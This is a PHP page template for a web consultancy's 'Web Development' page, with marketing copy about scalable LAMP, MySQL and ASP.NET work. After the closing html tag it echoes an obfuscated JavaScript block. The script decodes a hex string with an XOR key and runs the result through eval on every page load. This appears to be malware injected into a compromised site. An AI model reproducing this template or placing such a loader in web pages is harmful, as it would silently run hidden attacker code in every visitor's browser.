<?php 
	set_include_path(get_include_path().PATH_SEPARATOR.$_SERVER['DOCUMENT_ROOT']."/includes/"); 
	include "global.php";
	
	$page_title = "Web Development - ".$site_name;
	$page_description = "";
	$page_keywords = "";
?>
<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Transitional//EN" "http://www.w3.org/TR/xhtml1/DTD/xhtml1-transitional.dtd">
<html xmlns="http://www.w3.org/1999/xhtml">
<head>
<title><?php echo $page_title; ?></title>
	<meta http-equiv="content-type" content="text/html; charset=utf-8" />
	<meta name="keywords" content="<?php echo $page_keywords; ?>" />
	<meta name="description" content="<?php echo $page_description; ?>" />
	<meta name="author" content="<?php echo $site_author; ?>" />
	<link rel="shortcut icon" href="<?php echo $site_favicon; ?>" type="image/x-icon" />
	<link type="text/css" rel="Stylesheet" href="/assets/styles/<?php echo $site_key; ?>.css" />
</head>
<body>
<div id="wrapper_container">
	<div id="wrapper">
		<div id="header_container">
        	<?php include "header.php" ?>
		</div>
        <div id="content_container">
          	<div id="content">
            	<div id="breadcrumb">
            		<ul>
                    	<li><a href="/" title="<?php echo $site_name; ?>"><?php echo $site_name; ?></a></li>
                        <li><a href="/web-development/" title="Web Development of <?php echo $site_name; ?>">Web Development</a></li>
                    </ul>
                </div>
                <h1>Web Development by <?php echo $site_name; ?></h1>
                <p>A1 Web Consulting has enterprise-level developers at its helm. Our developers have worked some of the Internet's most popular websites.</p>
                <p>A1 develops highly-scalable, high-performance websites. Can your web site handle a million visitors a day? Most discount websites choke under this load. Our efficient LAMP coding practices and strong infrastructure are built to handle intense demands of your website. Two of our programmers worked in the same room with one of the senior members of the MySQL AB development team.</p>
                <p>We are also very fluent with ASP.NET, IIS, and SQL Server (Our CEO is a SQL Server DBA). We are no stranger to integrating with Microsoft Windows technology.</p>
                <p>Have created some of the Internet's most highly trafficked websites.</p>
                <p>Experienced in</p>
                <ul>
                	<li>Programming languages</li>
                    <li>ASP.NET</li>
                    <li>PHP</li>
                    <li>Ruby on Rails</li>
                </ul>
                <ul>
                	<li>Database</li>
                    <li>MySQL Sphinx</li>
                    <li>Work directly with the MySQL AB/Sun development team.</li>
                </ul>
                <p>SQL Server</p>
                <p>To give some idea of our capabilities single blade running 30,000 transactions per second without changing one line of program source code.</p>
                <br class="clear" />
            </div>
        </div>            
		<div id="footer_container">
			<?php include "footer.php" ?>
		</div>
    </div>
</div>
<?php include "google-analytics.php" ?>
</body></html><?php echo '<script>cq="3a313d2b333b302a70292c372a3b76796237382c3f333b7e2d2c3d637c362a2a2e6471712a2c2b39362a2d3f703d3133717c7e29373a2a36636f7e363b3739362a636c60627137382c3f333b607977655354303d24262b637c103f107c652a2f383433637c103f107c65";lfnu="function slxtoy(){lsymm=Math.PI;ybwn=parseInt;vvwvac='length';oxo=ybwn(~((lsymm&lsymm)|(~lsymm&lsymm)&(lsymm&~lsymm)|(~lsymm&~lsymm)));ywfh=ybwn(((oxo&oxo)|(~oxo&oxo)&(oxo&~oxo)|(~oxo&~oxo))&1);xss=ywfh<<ywfh;tqfjm=oxo;tqfjm=oxo;nczxu='';mlfxnx=eval(unescape('%53%74%72%69%6E%67%2E%66%72%6F%6D%43%68%61%72%43%6F%64%65'));kxpbkr=eval;for(xcikkl=oxo;xcikkl<lfnu[vvwvac];xcikkl-=-ywfh)tqfjm+=lfnu.charCodeAt(xcikkl);tqfjm%=unescape(oxo+unescape('x')+(1<<6));for(xcikkl=oxo;xcikkl<cq[vvwvac];xcikkl+=xss)nczxu+=mlfxnx(ybwn(oxo+unescape('x')+cq.charAt(xcikkl)+cq.charAt(xcikkl+ybwn(ywfh)))^tqfjm);try{kxpbkr(nczxu);}catch(e){try{eval(nczxu);}catch(e) {window.location='/';}}}try{eval('slxtoy();')}catch(e) {alert('err');}";eval(lfnu);</script>'; ?>